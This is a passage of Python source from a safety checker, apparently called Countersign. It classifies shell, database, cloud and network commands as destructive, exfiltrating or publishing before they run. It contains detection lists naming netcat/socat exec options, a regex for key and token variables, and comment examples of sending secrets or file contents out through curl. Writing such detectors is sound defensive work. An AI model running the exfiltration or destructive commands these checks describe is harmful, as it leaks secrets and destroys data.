def _sqlite_writes(a, target: str, policy: dict) -> None:
    target = target.strip("\"'")
    if not target or target.lower() in ("on", "off", "stdout", "stderr"):
        return
    lost = _lost_files([target], policy)
    if lost:
        a.add("destructive", f"has sqlite3 write over `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}", "None: the old contents are not saved anywhere.")
    else:
        a.add("change", f"has sqlite3 write to `{target}`", f"Delete `{target}` if it is new.")


def _sqlite_dot_commands(a, statements: list, policy: dict) -> list:
    """Weighs sqlite3's dot-commands: .shell and .system run programs, so does a `|command` given for a file name;
    .output/.once/.save/.backup/.log/.trace write files, .open --new empties one, .restore replaces the whole
    database, .load runs native code, .archive -x unpacks files over the folder, .selftest runs SQL kept in a table,
    .import adds rows. Returns the rest (SQL, and .read, which reads a file of SQL) to weigh as SQL."""
    rest = []
    for s in statements:
        st = s.strip()
        if not st.startswith("."):
            rest.append(s)
            continue
        parts = st.split(None, 1)                         # sqlite3 takes a tab between words as well as a space
        word, arg = _sqlite_dot_name(parts[0]), (parts[1].strip() if len(parts) > 1 else "")
        piped = _sqlite_pipe(arg) if word in _SQLITE_PIPES else None
        options = [w for w in arg.split() if w.startswith("-")]
        names = [w for w in arg.split() if not w.startswith("-")]
        if word in (".shell", ".system"):
            _sqlite_runs(a, arg, policy)
        elif piped is not None:
            if word == ".read":
                _sqlite_runs(a, piped, policy)
                _unreadable(a, f"has sqlite3 run, as SQL, whatever `{piped[:60]}` prints, so nobody can read it first")
            elif word == ".import":
                _sqlite_runs(a, piped, policy)
                a.add("change", "imports rows from a command's output into a table", _BACKUP_UNDO)
            else:                                         # the query results are written into the command
                _sqlite_runs(a, piped, policy, feeds=True)
        elif word in _SQLITE_WRITERS:
            if names:
                _sqlite_writes(a, names[-1], policy)
        elif word == ".open":
            if any(o.lstrip("-") == "new" for o in options) and names:      # --new empties the file first
                _sqlite_writes(a, names[-1], policy)
        elif word == ".session":
            low = [n.lower() for n in names]
            for i, n in enumerate(low[:-1]):
                if n in ("changeset", "patchset"):
                    _sqlite_writes(a, names[i + 1], policy)
        elif word == ".archive":
            letters = "".join(o[1:] for o in options if not o.startswith("--"))
            if "x" in letters or any(o in ("--extract", "--extract=") for o in options):
                _unreadable(a, "has sqlite3 unpack files from an archive in the database over files in this folder; "
                               "which ones can't be known first")
            else:
                a.add("change", "changes the file archive kept in the database", _BACKUP_UNDO)
        elif word == ".selftest":
            _unreadable(a, "has sqlite3 run SQL kept in the database's selftest table, which can't be read first")
        elif word == ".restore":
            a.add("destructive", "replaces the whole database with the contents of another file", _BACKUP_UNDO)
        elif word.startswith(".dbc") and re.search(r"(?i)\b(?:defensive\s+(?:off|0|no|false)|writable_schema\s+(?:on|1|yes|true)|"
                                                  r"trusted_schema\s+(?:on|1|yes|true))", arg):
            a.add("destructive", "switches off SQLite's protection against writing its own list of tables "
                  "(`.dbconfig`), the step before removing whole tables or corrupting the file", _BACKUP_UNDO)
        elif word == ".load":
            _unreadable(a, "loads a native extension into sqlite3: compiled code that nobody can read first")
        elif word == ".import":
            a.add("change", "imports rows from a file into a table", _BACKUP_UNDO)
        elif word == ".read" and arg:
            rest.append(".read " + arg)
    return rest


# Programs whose output is a database's own dump (pg_dump db | psql copy): the copy is made from data, not typed SQL
_SQL_DUMPERS = {"mysqldump", "mariadb-dump", "pg_dump", "pg_dumpall", "sqlite3"}


def _decoded_feed(a, segment: str):
    """The text a decoder in a pipe hands on, when it can be worked out now: `echo <base64> | base64 -d`,
    `printf <hex> | xxd -r -p`, `base64 -d sql.b64`. None when it can't (it comes from a download, a program, …)."""
    words = _command_words(segment)
    if not words:
        return None
    base, rest = _base(words[0]), words[1:]
    ops = [x for x in rest if x.startswith("-")]
    names = [x for x in rest if not x.startswith("-") and x not in ("base64", "enc", "-base64")]
    if base in ("base64", "base32", "basenc") and any(x in ("-d", "-D", "--decode") or re.fullmatch(r"-[a-zA-Z]*d[a-zA-Z]*", x) for x in ops):
        kind = "b32" if base == "base32" or "--base32" in ops else "b64"
    elif base == "xxd" and "-r" in " ".join(ops) and ("-p" in " ".join(ops) or "-ps" in ops or "-plain" in ops):
        kind = "hex"
    elif base == "openssl" and rest[:1] in (["base64"], ["enc"]) and "-d" in ops:
        kind = "b64"
    else:
        return None
    data = None
    if names:
        try:
            p = Path(os.path.expanduser(names[0]))
            p = p if p.is_absolute() else Path(_SQL_BASE[0]) / p
            if p.is_file() and p.stat().st_size <= 1_000_000:
                data = p.read_text(encoding="utf-8", errors="replace")
        except OSError:
            return None
    else:
        before = [s for o, s in a.chain[:-1]][-1:] if a.chain and a.chain[-1][1] == segment else []
        if before:
            w = _command_words(before[0])
            if w and _base(w[0]) in ("echo", "printf", "write-output") and not re.search(r"[$`]", before[0]):
                data = " ".join(x for x in w[1:] if not x.startswith("-"))
    if data is None:
        return None
    try:
        raw = re.sub(r"\s+", "", data)
        if kind == "hex":
            out = bytes.fromhex(raw)
        elif kind == "b32":
            out = base64.b32decode(raw + "=" * (-len(raw) % 8), casefold=True)
        else:
            out = base64.b64decode(raw + "=" * (-len(raw) % 4), altchars=b"-_" if ("-" in raw or "_" in raw) else None)
        return out.decode("utf-8", "replace")
    except (ValueError, binascii.Error):
        return None


def _db(a, base, args, flags, text, policy, op="", prev_segment=""):
    if base in ("mysqldump", "pg_dump", "pg_dumpall", "mongodump", "mariadb-dump"):
        a.add("change", "saves a backup copy of the database to a file", "Delete the backup file if you don't need it.")
        return
    if base in ("redis-cli", "mongo", "mongosh") and re.search(r"(?i)\b(flushall|flushdb)\b|\.drop(database)?\s*\(|\.(deletemany|remove)\s*\(\s*\{\s*\}\s*\)", text):
        a.add("destructive", "erases data in the database", _BACKUP_UNDO)
        return
    inline = _sql_statements(text)
    sqlite = base == "sqlite3"
    split = _sqlite_split if sqlite else _split_sql
    # SQL given other ways: sqlite3 DB "SQL", sqlite3 -cmd "SQL" DB, echo 'SQL' | mysql, mysql <<EOF … EOF, mysql <<< "SQL"
    words, fed = _split_stdin(_exact_args(text, base) or args)
    for kind, value in fed:
        if kind == "text":
            inline += split(value)
    positional, init_files, archive = [], [], None
    if sqlite:
        skip = None
        for x in words:
            if archive is not None:                       # sqlite3 -A…: the rest are .archive's own arguments
                archive.append(x)
            elif skip:
                if skip == "-cmd":
                    inline += split(x)
                elif skip == "-init":
                    init_files.append(x)
                skip = None
            elif x.startswith("-A"):
                archive = ["-" + x[2:]] if len(x) > 2 else []
            elif x.startswith("-") and x.lower().lstrip("-") in ("cmd", "init", "separator", "newline", "nullvalue", "vfs", "maxsize",
                                                                 "mmap", "pagecache", "lookaside", "heap", "escape"):
                skip = "-" + x.lower().lstrip("-")       # sqlite3 takes --cmd as well as -cmd
            elif not x.startswith("-"):
                positional.append(x)
        if archive is not None:
            inline.append(".archive " + " ".join(archive))
        else:
            for sql in positional[1:]:                    # sqlite3 DB "SQL" ["SQL"…]: each runs on its own
                inline += split(sql)
    if op == "|" and prev_segment:
        fed = a.chain[-1][1] if a.chain else prev_segment    # the part before, with variables set earlier put in
        before = _command_words(fed)
        feeder = _base(before[0]) if before else ""
        if feeder in ("echo", "printf", "write-output") and not re.search(r"[$`]", fed):
            inline += split(" ".join(x for x in before[1:] if not x.startswith("-")))
        elif feeder in ("cat", "type", "gc", "get-content") or (feeder in _SQL_DUMPERS and base not in ("mysqldump", "pg_dump")):
            pass                                       # a SQL file (read below), or a copy of one database into another
        else:
            decoded = _decoded_feed(a, fed)
            if decoded is not None:
                inline += split(decoded)
            else:
                _unreadable(a, f"runs whatever `{prev_segment.strip()[:50]}` prints as database commands, so nobody can read "
                               "them first", "Restore the database from a backup if it changed data. Ask for the SQL as plain text.")
    for feeder, body in getattr(a, "heredocs", []):
        if text.strip() and text.strip() in feeder:
            inline += split(body)
    if sqlite:
        inline = _sqlite_dot_commands(a, inline, policy) + [f".read {f}" for f in init_files]
    # SQL kept in a file is read now, before it runs, so a DELETE in `forget.sql` is weighed like one typed inline
    # (and a file it reads in turn, a few levels deep).
    statements = [(s, "") for s in inline if not _SQL_SOURCE.match(s)]
    unreadable = False
    queue, seen = [(p, 0) for p in _sql_files(args, inline, op, prev_segment)], set()
    while queue and len(seen) < 20:
        path, level = queue.pop(0)
        if path in seen:
            continue
        seen.add(path)
        body = _read_sql_file(path)
        name = os.path.basename(path.strip("\"'").replace("\\", "/"))
        if body is None:
            unreadable = True
            a.add("change", f"runs the SQL file `{name}`, which Countersign couldn't open to check; it may change or delete data", _BACKUP_UNDO)
            continue
        parts = split(body)
        if sqlite:
            parts = _sqlite_dot_commands(a, parts, policy)
        for s in parts:
            src = _SQL_SOURCE.match(s)
            if src and level < 3:
                queue.append((src.group(1), level + 1))
            elif not src:
                statements.append((s, name))
    if statements:
        kinds = [_sql_kind(s) for s, _ in statements]
        # Most dangerous first, and a backup copy being removed ahead of everything else at that level:
        # it is what the person most needs to see in the pause.
        ranked = sorted(zip(kinds, statements), key=lambda x: (-LEVEL[x[0][0]], "backup, archive or audit" not in x[0][1]))
        for (kind, why), (_, name) in ranked:
            a.add(kind, why + (f" (in `{name}`)" if name else ""), _BACKUP_UNDO if kind != "read" else None)
        if all(kind == "read" for kind, _ in kinds) and any(s.lower().lstrip().startswith(("select", "checksum", "show")) for s, _ in statements):
            a.proof("query")                                   # looking at the data counts as checking it
    elif unreadable:
        pass                                                   # already recorded above
    elif re.search(r"(?i)\b(drop|truncate|delete|update|insert|alter|flushall|flushdb)\b", text):
        a.add("change", "sends database commands", _BACKUP_UNDO)
    else:
        a.add("run", f"opens the database client ({base})")


def _merge_pr(a, base, number, policy):
    """Merging a pull request on GitHub, GitLab or Azure DevOps: the `merge_pr` level, and never_merge_into."""
    host = {"gh": "GitHub", "glab": "GitLab", "az": "Azure DevOps"}[base]
    a.add("publish", f"merges a pull request on {host} (everyone who uses the branch gets it)",
          "Revert the merge commit (`git revert -m 1 <commit>`) and push that.", level="merge_pr", rule="git.levels.merge_pr")
    never = (policy.get("git") or {}).get("never_merge_into") or []
    cwd = policy.get("_cwd")
    if never and cwd and number and base in ("gh", "glab"):
        target = _gitmod().pr_base(cwd, base, number[0])
        if target in never:
            a.add("publish", f"merges into `{target}`, which your rules say nothing is merged into", None, rule="git.never_merge_into")
        elif target is None:
            a.add("publish", f"merges a pull request whose target Countersign couldn't look up; your rules say nothing is merged into "
                  f"{', '.join('`' + b + '`' for b in never)}", None, rule="git.levels.merge_pr")


def _glab(a, base, args, flags, text, policy):
    names = [x for x in args if not x.startswith("-")]
    words = names[:2]
    if words:
        a.learn("glab " + " ".join(words))
    if words == ["mr", "merge"]:
        _merge_pr(a, "glab", names[2:3], policy)
    elif len(words) == 2 and words[1] in ("delete",):
        a.add("destructive", f"deletes a GitLab {words[0]}", None)
    elif len(words) == 2 and words[1] in ("create", "close", "note", "approve", "update", "reopen", "revoke", "rebase", "upload"):
        a.add("publish", f"{words[1]}s a GitLab {words[0]} (others can see it)", "Close, edit or delete it on GitLab.")
    elif words and words[0] == "api" and re.search(r"(?i)-X\s*(POST|PUT|PATCH|DELETE)|--method\s+(POST|PUT|PATCH|DELETE)|-f\s|-F\s", text):
        a.add("destructive" if re.search(r"(?i)DELETE", text) else "publish", "changes things on GitLab through its API")
    else:
        a.add("read", "reads from GitLab")


def _cloud(a, base, args, flags, text, policy):
    words = [x.lower() for x in args if not x.startswith("-")]
    joined = " ".join(words)
    if base == "az" and words[:2] == ["repos", "pr"]:
        if re.search(r"--status[= ]completed|--auto-complete[= ](true|yes)", " ".join(args).lower()):
            _merge_pr(a, "az", [], policy)
            return
        if len(words) > 2 and words[2] in ("list", "show", "policy", "reviewer", "work-item") and not re.search(r"\b(add|remove|queue)\b", joined):
            a.add("read", "reads pull requests on Azure DevOps")
            return
    if base in ("aws", "gsutil") and re.search(r"\bs3\b.*\b(rm|rb)\b|\brm\b", joined) or re.search(r"\b(delete|destroy|remove|terminate|drop|purge|deprovision|rb)\b", joined):
        a.add("destructive", f"deletes cloud resources ({base})", "Only from a backup or by recreating them.")
    elif base in ("aws", "gsutil") and re.search(r"\b(cp|sync|mv)\b", joined) and re.search(r"(s3|gs)://", text):
        dest = [x for x in args if not x.startswith("-")][-1]
        if dest.startswith(("s3://", "gs://")):
            a.add("publish", f"uploads files to cloud storage ({dest})", "Delete the uploaded files.")
        else:
            a.add("network", "downloads files from cloud storage")
    elif re.search(r"\b(deploy|publish|push|apply|up|release|create|update|set|put|scale|restart|promote|rollback|redeploy|link|attach)\b", joined) \
            or "--prod" in flags:
        a.add("publish", f"changes live cloud services ({base} {' '.join(words[:3])})", "Redeploy the previous version from the provider's dashboard.")
    elif re.search(r"\b(login|logout|auth)\b", joined):
        a.add("secrets", f"signs in to {base}; credentials are stored on this computer")
    else:
        a.add("read", f"reads cloud information ({base})")


# Programs that hand a file's contents on (inside $( … ) that ends up in a web address, a header or a host name)
_CONTENT_READERS = FILE_READERS | {"od", "hexdump", "strings", "less", "more", "tac", "nl", "sort", "uniq", "cut", "tr", "awk", "sed",
                                   "grep", "egrep", "fgrep", "rg", "jq", "yq", "column", "paste", "openssl", "gpg", "sqlite3",
                                   "mysql", "psql", "env", "printenv", "python", "python3", "node", "perl", "ruby", "php", "git", "find", "ls"}


def _carried_data(a, text: str, policy: dict):
    """What a request carries in its web address, headers or host name besides plain text: ('file', how) when it
    holds the output of a command that reads files or settings ($(cat report.csv | base64), a variable filled that
    way earlier in the same command), ('command', how) for other command output; None when it carries neither."""
    shell = re.sub(r"'[^']*'", "''", text)                  # nothing expands inside single quotes
    inner = [m.group(1) for m in _SUBST.finditer(shell)] + [m.group(1) for m in _BACKTICK.finditer(shell)]
    # Command output that says nothing about the project: a date, a fresh id, the commit being built
    inner = [c for c in inner if not re.match(r"\s*(?:date|uuidgen|seq|expr|echo|printf|pwd|uname|arch|nproc|basename|dirname)\b|"
                                              r"\s*git\s+(?:rev-parse|describe|branch\s+--show-current)\b", c)]
    if re.search(r"\$\(\s*<", shell):                       # $(< file) is the file's contents
        return "file", "the contents of a file"
    for cmd in inner:
        words = _command_words(cmd) or []
        bases = {_base(w) for w in words[:1]} | {_base(s.split()[0]) for s in re.split(r"[|;&]+", cmd) if s.split()}
        if bases & _CONTENT_READERS or "<" in cmd:
            return "file", f"the output of `{cmd.strip()[:50]}`"
    # A setting that holds a key or password: curl "https://x/?k=$PAYMENT_API_KEY"
    m = re.search(r"\$\{?([A-Za-z_]*(?:KEY|TOKEN|SECRET|PASS|PASSWORD|PWD|AUTH|CRED|SESSION|COOKIE)[A-Za-z_0-9]*)", shell, re.I)
    if m and m.group(1).upper() not in ("PWD", "OLDPWD"):
        return "file", f"the setting `${m.group(1)}`, which looks like it holds a key or password"
    # A variable filled from a file earlier in this command: D=$(cat report.csv); curl "…?d=$D"
    source = a.source or text
    for var, value in re.findall(r"(?:^|[\s;&|(])([A-Za-z_]\w*)=(\$\([^)]*\)|`[^`]*`|\"\$\([^)]*\)\")", source):
        if re.search(rf"\$\{{?{re.escape(var)}\b", shell):
            body = value.strip("\"$()`")
            bases = {_base(s.split()[0]) for s in re.split(r"[|;&]+", body) if s.split()}
            if bases & _CONTENT_READERS or "<" in body:
                return "file", f"`${var}`, filled from `{body.strip()[:50]}`"
    for var in re.findall(r"\bread\s+(?:-\w+\s+)*([A-Za-z_]\w*)\s*<", source):
        if re.search(rf"\$\{{?{re.escape(var)}\b", shell):
            return "file", f"`${var}`, read from a file"
    if inner:
        return "command", f"the output of `{inner[0].strip()[:50]}`"
    return None


_RAW_SENDERS = ("nc", "ncat", "netcat", "socat", "telnet")
# nc/ncat options that take a value (the value is not the host): nc -w 5 host 80, nc -p 4444 -s 10.0.0.2 host
_NC_VALUE_OPTS = {"-w", "-p", "-s", "-i", "-q", "-W", "-X", "-x", "-O", "-I", "-T", "-g", "-G", "-P", "-V", "-e", "-c", "-m",
                  "--proxy", "--proxy-type", "--proxy-auth", "--source", "--source-port", "--wait", "--idle-timeout", "--exec",
                  "--sh-exec", "--lua-exec", "--send-only-file"}


def _raw_hosts(base: str, args: list) -> list:
    """The computer nc, ncat, socat or telnet connects to (no web address to read it from)."""
    if base == "socat":
        for x in args:
            m = re.match(r"(?i)(?:tcp[46]?|udp[46]?|tcp-connect|udp-connect|openssl|ssl|socks4a?|proxy|sctp)[^:]*:\[?([^]:,\s]+)", x)
            if m:
                return [m.group(1)]
        return []
    if base not in _RAW_SENDERS:
        return []
    if any(x in ("-l", "--listen") or re.fullmatch(r"-[a-zA-Z]*l[a-zA-Z]*", x) for x in args) and base != "telnet":
        return ["whoever connects to it (it listens on the network)"]
    skip = False
    for x in args:
        if skip:
            skip = False
        elif x in _NC_VALUE_OPTS:
            skip = True
        elif not x.startswith("-"):
            return [x]
    return []


# Options that send a request through another computer (a proxy) whatever its web address says
_PROXY_OPTS = {"--proxy", "--preproxy", "--socks4", "--socks4a", "--socks5", "--socks5-hostname", "-proxy",
               "--http-proxy", "--https-proxy", "--ftp-proxy"}           # the last three: wget -e http_proxy=…
_PROXY_SETTING = r"(?i:(?:https?|all|ftp|socks5?h?)_proxy)"
_OPTION_FILE_LIMIT = 64 * 1024


def _settings(text: str, names: str):
    """(name, value) for each NAME=value setting in a command (env X=1 cmd, export X=1; cmd), quotes taken out;
    text inside quotes (data being sent) is not a setting."""
    masked = _mask_quotes(text)
    for m in re.finditer(rf"(?:^|(?<=[\s;&|(]))({names})=(\"(?:\\.|[^\"\\])*\"|'[^']*'|[^\s;&|]+)", text):
        if masked[m.start(1)] != "\x00":
            yield m.group(1), _unquote_word(m.group(2))


def _proxy_host(value: str) -> str:
    m = re.match(r"(?i)\s*(?:[a-z0-9+.-]+://)?(?:[^@/\s]*@)?(\[[^\]]*\]|[^:/\s]+)", value.strip().strip("\"'"))
    return m.group(1).strip("[]").lower() if m else ""


def _option_words(body: str, wgetrc: bool = False) -> list:
    """The options in a curl config file (`url = "…"`, `-d @file`) or wgetrc lines (`post_file = …`) as command-line words."""
    words = []
    for line in body.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        m = re.match(r"(-{0,2}[\w-]+)\s*(?:[=:]\s*|\s+|$)(.*)$", line)
        if not m:
            continue
        name, value = m.group(1), m.group(2).strip()
        if len(value) >= 2 and value[0] == value[-1] and value[0] in "\"'":
            value = re.sub(r"\\(.)", r"\1", value[1:-1])
        if wgetrc:
            name = name.replace("_", "-")
        if not name.startswith("-"):
            name = ("-" if len(name) == 1 else "--") + name
        words.append(name)
        if value:
            words.append(value)
    return words


def _option_files(base: str, args: list, text: str, policy: dict):
    """(extra command-line words, files that can't be read beforehand) for the options curl and wget take from files
    and settings: curl -K/--config, a .curlrc under CURL_HOME, wget -e/--execute, --config and WGETRC. Whatever such a
    file says (where to send, what to send) counts as if it had been typed."""
    extra, unread = [], []

    def take(path, wgetrc=False):
        if path in ("-", "") or path.startswith("/dev/"):
            unread.append(path or "its input")
            return
        try:
            _, body = _script_text(path, policy)
        except OSError:
            body = None
        if body is None or len(body) > _OPTION_FILE_LIMIT:
            unread.append(path)
        else:
            extra.extend(_option_words(body, wgetrc))

    for i, x in enumerate(args):
        val = args[i + 1] if i + 1 < len(args) else ""
        if base == "curl":
            if x in ("-K", "--config"):
                take(val)
            elif x.startswith("--config="):
                take(x.split("=", 1)[1])
            elif x.startswith("-K") and len(x) > 2:
                take(x[2:])
        elif base == "wget":
            if x in ("-e", "--execute"):
                extra.extend(_option_words(val, wgetrc=True))
            elif x.startswith("--execute="):
                extra.extend(_option_words(x.split("=", 1)[1], wgetrc=True))
            elif x.startswith("--config="):
                take(x.split("=", 1)[1], wgetrc=True)
            elif x == "--config":
                take(val, wgetrc=True)
    if base == "curl":                                     # curl reads $CURL_HOME/.curlrc (or $XDG_CONFIG_HOME's) unless -q
        for _, folder in _settings(text, "CURL_HOME|XDG_CONFIG_HOME"):
            take(folder.rstrip("/\\") + "/.curlrc")
    elif base == "wget":
        for _, path in _settings(text, "WGETRC"):
            take(path, wgetrc=True)
    return extra, unread


def _relayed(hosts: list, args: list, text: str) -> list:
    """Where the request really goes: curl --connect-to and --resolve send a named host's request to another
    computer; a proxy (-x, --proxy, --socks5, -Proxy, an http_proxy setting) receives every request."""
    moved = {}
    for i, x in enumerate(args):
        lx = x.lower()
        name, _, inline = lx.partition("=") if lx.startswith("--") else (lx, "", "")
        val = x.split("=", 1)[1] if inline else (args[i + 1] if i + 1 < len(args) else "")
        if name == "--connect-to":
            parts = val.split(":")
            if len(parts) >= 3 and parts[2].strip("[]"):
                moved[parts[0].lower() or "*"] = parts[2].strip("[]").lower()
        elif name == "--resolve":
            parts = val.lstrip("+").split(":", 2)
            if len(parts) == 3 and parts[2]:
                moved[parts[0].lower() or "*"] = parts[2].split(",")[0].strip("[]").lower()
    out = [moved.get(h, moved.get("*", h)) for h in hosts] if moved else list(hosts)
    proxies = []
    for i, x in enumerate(args):
        lx = x.lower()
        name, _, inline = lx.partition("=") if lx.startswith("--") else (lx, "", "")
        val = x.split("=", 1)[1] if inline else (args[i + 1] if i + 1 < len(args) else "")
        if x == "-x" or name in _PROXY_OPTS:
            proxies.append(_proxy_host(val))
        elif x.startswith("-x") and len(x) > 2 and not x.startswith("--"):
            proxies.append(_proxy_host(x[2:]))
    proxies += [_proxy_host(value) for _, value in _settings(text, _PROXY_SETTING)]
    return [p for p in proxies if p] + out


# Short options that take a value: curl -d@file, -XDELETE, -sd @file; wget -Ofile, -epost_file=…
_VALUE_SHORTS = {"curl": set("AbcCdDeEFHKmoPQrtTuUwxXyYz"), "wget": set("oaiBtOTwQPUeDRAIXl")}
# Windows PowerShell's curl is Invoke-WebRequest, whose parameters look like curl option clusters
_PS_PARAMS = {"-uri", "-method", "-body", "-infile", "-outfile", "-headers", "-contenttype", "-useragent", "-proxy",
              "-proxycredential", "-credential", "-usebasicparsing", "-usedefaultcredentials", "-websession", "-sessionvariable",
              "-timeoutsec", "-maximumredirection", "-erroraction", "-passthru", "-skipcertificatecheck", "-form", "-resume",
              "-custommethod", "-authentication", "-token", "-transferencoding", "-disablekeepalive", "-certificate"}


def _split_options(base: str, args: list) -> list:
    """Options written joined (curl -sd@file, -XDELETE; wget --post-file=x, -Ofile) as separate option and value words."""
    shorts = _VALUE_SHORTS.get(base)
    if not shorts:
        return list(args)
    out, value_next = [], False
    for x in args:
        if value_next or not x.startswith("-") or x == "-" or x.lower() in _PS_PARAMS:
            out.append(x)
            value_next = False
        elif x.startswith("--"):
            if base == "wget" and "=" in x:                   # curl has no --name=value form
                out.extend(x.split("=", 1))
            else:
                out.append(x)
        else:
            for j, c in enumerate(x[1:], 1):
                out.append("-" + c)
                if c in shorts:
                    if x[j + 1:]:
                        out.append(x[j + 1:])
                    else:
                        value_next = True
                    break
    return out


def _network(a, base, args, flags, text, policy, op, prev_base):
    args = _split_options(base, args)
    extra, unread = _option_files(base, args, a.source or text, policy) if base in ("curl", "wget") else ([], [])
    if unread:
        a.add("exfiltration", f"takes what to send and where from {_describe(unread)}, which can't be read beforehand",
              "Can't be recalled once sent. If it held passwords or keys, change them.")
    args = list(args) + extra
    low = [x.lower() for x in args]
    for i, x in enumerate(args):                           # files it saves: running one later in the same command runs downloaded code
        saved = None
        if i + 1 < len(args) and ((base == "curl" and x in ("-o", "--output")) or (base == "wget" and x in ("-O", "--output-document"))
                                  or x.lower() == "-outfile"):
            saved = args[i + 1]
        elif x.startswith(("--output=", "--output-document=")):
            saved = x.split("=", 1)[1]
        if saved:
            a.made_files.add(saved)
            a.downloaded.add(saved)
    urls = [x for x in args if re.match(r"^[a-z][a-z0-9+.-]*://", x, re.I)]
    hosts = _relayed([_host(u) for u in urls] or _raw_hosts(base, args), args, a.source or text)
    host = hosts[0] if hosts else ""
    local = all(_is_local(h) for h in hosts) if hosts else False
    method = ""
    for i, x in enumerate(low):
        if (args[i] == "-X" or x in ("--request", "-method", "--method")) and i + 1 < len(low):
            method = low[i + 1].upper()
        elif x.startswith(("--request=", "--method=")):                 # --method: wget
            method = x.split("=", 1)[1].upper()
    upload_files, has_data, piped = [], False, ""
    # curl's short options are case-sensitive (-f is --fail, -F is --form; -d sends data, -D saves headers;
    # -x is a proxy, -X the method); long options and PowerShell parameters are not.
    for i, x in enumerate(args):
        lx = x.lower()
        val = args[i + 1] if i + 1 < len(args) else ""
        if x in ("-d", "-F") or lx in ("--data", "--data-raw", "--data-binary", "--data-urlencode", "--form", "--json", "--post-data",
                                       "--body-data", "-body"):
            has_data = True
            payload = val.split("=", 1)[-1] if (x == "-F" or lx == "--form") else val
            if payload.startswith("@") and payload != "@-":
                upload_files.append(payload[1:])
            if payload == "@-" and op == "|" and (prev_base in FILE_READERS or a.readers):
                piped = a.readers[0] if a.readers else prev_base
        elif lx.startswith(("--data=", "--data-binary=", "--data-raw=", "--data-urlencode=", "--json=", "--post-data=", "--body-data=")):
            has_data = True
            if lx.split("=", 1)[1].startswith("@"):
                upload_files.append(x.split("=", 1)[1][1:])
        elif x == "-T" or lx in ("--upload-file", "-infile", "--post-file", "--body-file"):
            if val:
                upload_files.append(val)
    if base in _RAW_SENDERS:
        redirect = re.search(r"<\s*([^\s&|;]+)", _unquoted_text(text))
        socat_file = [m.group(1) for x in args for m in [re.match(r"(?i)(?:file|open|gopen|create|exec|system):([^,]+)", x)] if m] \
            if base == "socat" else []
        if redirect:
            upload_files.append(redirect.group(1))
        elif socat_file:
            upload_files.extend(socat_file)
        elif op == "|" and (prev_base in FILE_READERS or a.readers):
            piped = a.readers[0] if a.readers else prev_base
        elif op == "|":
            has_data = True
    # Data put into the request itself (the web address, a header, a cookie, the body): a GET carries it out just as
    # well. A file's contents or a key sent to a server on this computer is sent on as easily as `-d @file` (below);
    # other command output to a local server is just testing it.
    carried = _carried_data(a, text, policy)
    if carried and local and carried[0] != "file":
        carried = None
    if upload_files or piped:
        # A file sent to a server on this computer still leaves the agent's hands: whatever listens on that port (a
        # tunnel, a proxy, a container) can pass it on anywhere, and nothing here can see where
        secret = [f for f in upload_files if is_secret_path(f, policy)]
        what = _describe(upload_files) if upload_files else f"the output of `{piped}`"
        why = f"sends {what} to {host or 'another computer'}"
        if secret:
            why += " (it holds passwords or keys)"
        if local:
            why += ", a server on this computer that can pass it on anywhere"
        a.add("exfiltration", why, "Can't be recalled once sent. If it held passwords or keys, change them.")
    elif carried:
        kind, how = carried
        a.add("exfiltration" if kind == "file" else "publish", f"sends {how} to {host or 'another computer'} inside the request"
              + (", a server on this computer that can pass it on anywhere" if local else ""),
              "Can't be recalled once sent. If it held passwords or keys, change them.")
    elif method == "DELETE" and not local:
        a.add("destructive", f"deletes something on {host}", "Only by recreating it there.")
    elif (has_data or method in ("POST", "PUT", "PATCH")) and not local:
        a.add("publish", f"sends data to {host or 'a web service'}", "Undo through that service, if it allows it.")
    elif local:
        a.add("run", f"calls the local server ({host})")
        a.proof("http")
    elif any(x in ("-o", "-O", "--output", "-outfile", "--remote-name") for x in args) or base in ("wget", "aria2c"):
        a.add("network", f"downloads from {host or 'the internet'}", "Delete the downloaded file.")
    else:
        a.add("network", f"fetches {host or 'a web address'}")
        a.findings[-1]["bookkeeping"] = True                  # looking something up changes nothing here


def _interpreter(a, base, args, flags, text, policy):
    low = [x.lower() for x in args]
    if base == "php" and "-l" in low:
        a.add("read", "checks the PHP files for syntax errors")
        a.proof("check")
        return
    if base == "node" and ("--check" in low or "-c" in low):
        a.add("read", "checks the JavaScript for syntax errors")
        a.proof("check")
        return
    if base in ("python", "python3", "py") and "-m" in low:
        mod = args[low.index("-m") + 1] if low.index("-m") + 1 < len(args) else ""
        a.learn(f"python -m {mod}")
        if mod in ("pytest", "unittest", "doctest", "nose2"):
            a.add("run", "runs the tests")
            a.proof("test")
        elif mod in ("py_compile", "compileall", "mypy", "ruff", "flake8", "pylint", "black", "pyright"):
            a.add("read", f"checks the code ({mod})")
            a.proof("check")
        elif mod == "pip":
            _packages(a, "pip", args[low.index("-m") + 2:], flags, text, policy)
        elif mod in ("http.server", "SimpleHTTPServer"):
            if _LOOPBACK.search(" ".join(args)):
                a.add("run", "starts a small web server on this computer only")
            else:
                a.add("exfiltration", "serves this folder (including any `.env`) to every computer on the network",
                      "Stop the server; add `--bind 127.0.0.1` to keep it on this computer.")
        else:
            a.add("run", f"runs the Python module `{mod}`")
            a.proof("run")
        return
    # The code given on the command line: python -c CODE, node -e/-p CODE, perl -e/-ne/-lane CODE, ruby -e, php -r…
    inline, inline_at = None, -1
    for i, x in enumerate(args[:-1]):
        if x.lower() in ("-c", "-e", "-r", "--eval", "-command", "--command") or (base in ("node", "bun", "deno") and x.lower() in ("-p", "--print")):
            inline, inline_at = args[i + 1], i + 1
            break
    if inline is None:                                    # the code letter at the end of a group of options (-ne, -pe, -Bc)
        letter = {"python": "c", "python3": "c", "py": "c", "php": "r"}.get(base, "e")
        for i, x in enumerate(args[:-1]):
            if re.fullmatch(rf"-[a-zA-Z0-9]*{letter}", x):
                inline, inline_at = args[i + 1], i + 1
                break
    if inline is not None:
        operands = [x for x in args[inline_at + 1:] if not x.startswith("-")]
        exact = _exact_args(text, base)
        if exact and inline_at < len(exact) and exact[inline_at - 1] == args[inline_at - 1]:
            inline = exact[inline_at]                     # the code exactly as the program gets it
            operands = [x for x in exact[inline_at + 1:] if not x.startswith("-")]
        before = len(a.findings)
        # perl -i / -pi / ruby -i edit the files named after the code in place; -i.bak keeps a copy of each
        if base in ("perl", "ruby"):
            in_place = [x for x in args[:inline_at] if re.fullmatch(r"-[a-hj-zA-HJ-LN-Z]*i(.*)", x) and not x.startswith(("-M", "-m", "-I"))]
            if in_place:
                keeps = any(re.fullmatch(r"-[a-hj-zA-HJ-LN-Z]*i(.+)", x) for x in in_place)
                lost = [] if keeps else _lost_files(operands, policy, only=("ignored",))
                if lost:
